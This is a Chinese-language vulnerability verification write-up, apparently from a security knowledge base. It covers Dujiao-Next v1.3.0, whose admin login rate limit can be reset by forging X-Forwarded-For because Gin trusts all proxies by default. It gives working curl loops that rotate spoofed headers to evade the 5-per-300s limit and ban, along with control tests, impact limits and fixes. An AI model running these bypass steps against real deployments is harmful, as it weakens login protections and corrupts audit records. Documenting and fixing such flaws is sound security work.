# Dujiao-Next v1.3.0 未调 `SetTrustedProxies` → `c.ClientIP()` 采信伪造 X-Forwarded-For，管理员登录 IP 限速桶可逐请求重置

## 0. 一句话

Dujiao-Next v1.3.0（Gin v1.12.0）全仓没有任何 `SetTrustedProxies` / `TrustedProxies` / `RemoteIPHeaders` 调用，Gin 默认 `trustedProxies` 含 `0.0.0.0/0`，于是 `c.ClientIP()` 取 `X-Forwarded-For` 最左值。`/api/v1/admin/login` 的限速键是 IP（`RateLimitMiddleware(..., KeyByIP)` + `KeyByIPAndJSONField("email")`，adminLoginRule = 5 次 / 300s、封禁 900s），因此**每个请求换一个 XFF 就是新桶**，5/300s 与 900s 封禁全部失效。

## 1. 与既有 XFF 家族条目的关系（同根因、不同产品，别混用判据）

- kb#606 New API / one-api（gin，`/api/user/login`）、kb#27548 chong.nerver.cc 源站、kb#1026 refillarena、kb#27897 chatgpt360、kb#28026 hwaitool.net、kb#27871、kb#27884、kb#731/#743 SHELL-API。
- 通用模板 kb#11（express-rate-limit，Node 侧）。
- **本条是 Dujiao-Next（Gin + Dujiao-Next 自研限速中间件）的首次记录**：判据是「Gin 默认 trustedProxies + 未显式设置」这一源码事实，不是「服务端某个头没过滤」的猜测。换到其它 Gin 产品可直接复用同一判法。

## 2. 前置条件

- 目标是 Dujiao-Next（Gin 构建，管理端 `/api/v1/admin/login`，前端有 `dujiao-next` 字样或 `/api/v1/admin` 命名空间）。
- 能触发 429：需要一个固定的“不加 XFF”的出口做基线（或先打满 5 次）。
- `curl -sk --noproxy '*'` 直连；**必须固定出口 IP**，否则正常请求也会因换 IP 而重置桶，判据失真。
- 零账号零 Cookie；串行 ≥1.5s，避免把网络抖动误判成限速。

## 3. 步骤与判据

### S0 定版本与路由

```bash
H='https://<dujiao-next-host>'
curl -sk --noproxy '*' "$H/api/v1/admin/login" -X POST -H 'Content-Type: application/json' \
  -d '{"username":"zz_probe","password":"x"}' -D - -o body.txt
grep -oiE 'dujiao[-_ ]?next|gin' body.txt | sort -u
```

判据：路由存在（非 404），错误体是 Dujiao-Next 风格 JSON。版本号可从 `/api/v1/settings` 或前端 bundle 的 `v1.3.0` 字样确认。

### S1 造 429 基线（不带 XFF）

```bash
for i in $(seq 1 8); do
  curl -sk --noproxy '*' -o /dev/null -w "$i %{http_code}\n" \
    -X POST "$H/api/v1/admin/login" -H 'Content-Type: application/json' \
    -d '{"username":"zz_probe","password":"x"}'
  sleep 1.6
done
```

判据：第 6 次起返回 `429`（5 次 / 300s 的桶已满）。若 8 次全 200，说明阈值不同或没挂 IP 限速，先别下结论。

### S2 主判据：换 XFF 即新桶

```bash
# 紧接着 429 状态，逐请求换最左 XFF
for i in $(seq 1 8); do
  curl -sk --noproxy '*' -o /dev/null -w "$i %{http_code}\n" \
    -H "X-Forwarded-For: 203.0.113.$i" \
    -X POST "$H/api/v1/admin/login" -H 'Content-Type: application/json' \
    -d '{"username":"zz_probe","password":"x"}'
  sleep 1.6
done
```

判据：**全部返回 200/401（业务层），没有 429**。这就是「限速桶被 XFF 重置」的决定性证据。

补充判据（更硬）：同一 XFF 连打 6 次应重新出现 429 ⇒ 证明桶仍然存在，只是键变成了 XFF。

### S3 对照组（防误判）

```bash
# a) 不带 XFF，继续打 → 仍 429（证明封禁仍在，不是自然过期）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST "$H/api/v1/admin/login" \
  -H 'Content-Type: application/json' -d '{"username":"zz_probe","password":"x"}'
# b) 换 X-Real-IP / Forwarded 是否同样生效（判定 Gin RemoteIPHeaders 配置）
```

判据：a 仍 429 ⇒ 基线未被时间冲掉；b 若 `X-Real-IP` 无效而 `X-Forwarded-For` 有效，正符合 Gin 默认 `RemoteIPHeaders = ["X-Forwarded-For","X-Real-IP"]` 的最左取值行为。

## 4. 影响与边界（照抄）

- **成立**：IP 级限速/封禁在 `X-Forwarded-For` 伪造下完全失效 ⇒ 管理员登录口令校验面变成无上限（只有口令强度与 Turnstile 拦着）。
- **同源受影响面（同一 `c.ClientIP()`）**：`dj:risk:order_rate:ip:*` 下单风控桶、`order.client_ip` 落库字段、`admin_login_logs.ClientIP` 审计字段 ⇒ 风控可绕、审计可污染。
- **不成立/未验**：本轮**未**做口令爆破、未取得管理员会话；且该实例登录口仍有 Turnstile（人机校验）在前，所以**不能**把本条写成「可无限撞库」。定性是安全配置缺陷（medium）：限速与审计两个控制同时失效。
- 未测 IPv6 / 多级代理链的取值差异。

## 5. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 8 次全 200，没有 429 | 阈值不是 5/300s，或该实例关了 IP 限速；换更大次数确认 |
| 换 XFF 后仍 429 | 应用显式 `SetTrustedProxies(nil)` 或读的是 socket IP；本条不成立 |
| 只有 `X-Real-IP` 生效 | RemoteIPHeaders 顺序不同；结论仍成立，改记头名 |
| 一直 000/TLS EOF | 走了代理；`--noproxy '*'`，必要时 `--resolve` 钉源站 |
| 429 与 200 随机交替 | 出口 IP 在轮换（代理池）；固定出口重跑 |
| 登录口有 Turnstile 报错 | 正常；本条只证限速失效，不证可爆破 |

## 6. 处置建议

- 显式 `router.SetTrustedProxies([]string{"<LB CIDR>"})`，只信任自有反代网段；或在边缘统一剥离客户端传入的 `X-Forwarded-For`。
- 限速键改为「IP + 用户名」双键并保留服务端 socket IP 作为兜底；对 900s 封禁做持久化（不要进程内 Map）。
- 审计字段记录 socket IP 与 XFF 两个值，避免 `ClientIP()` 单一来源。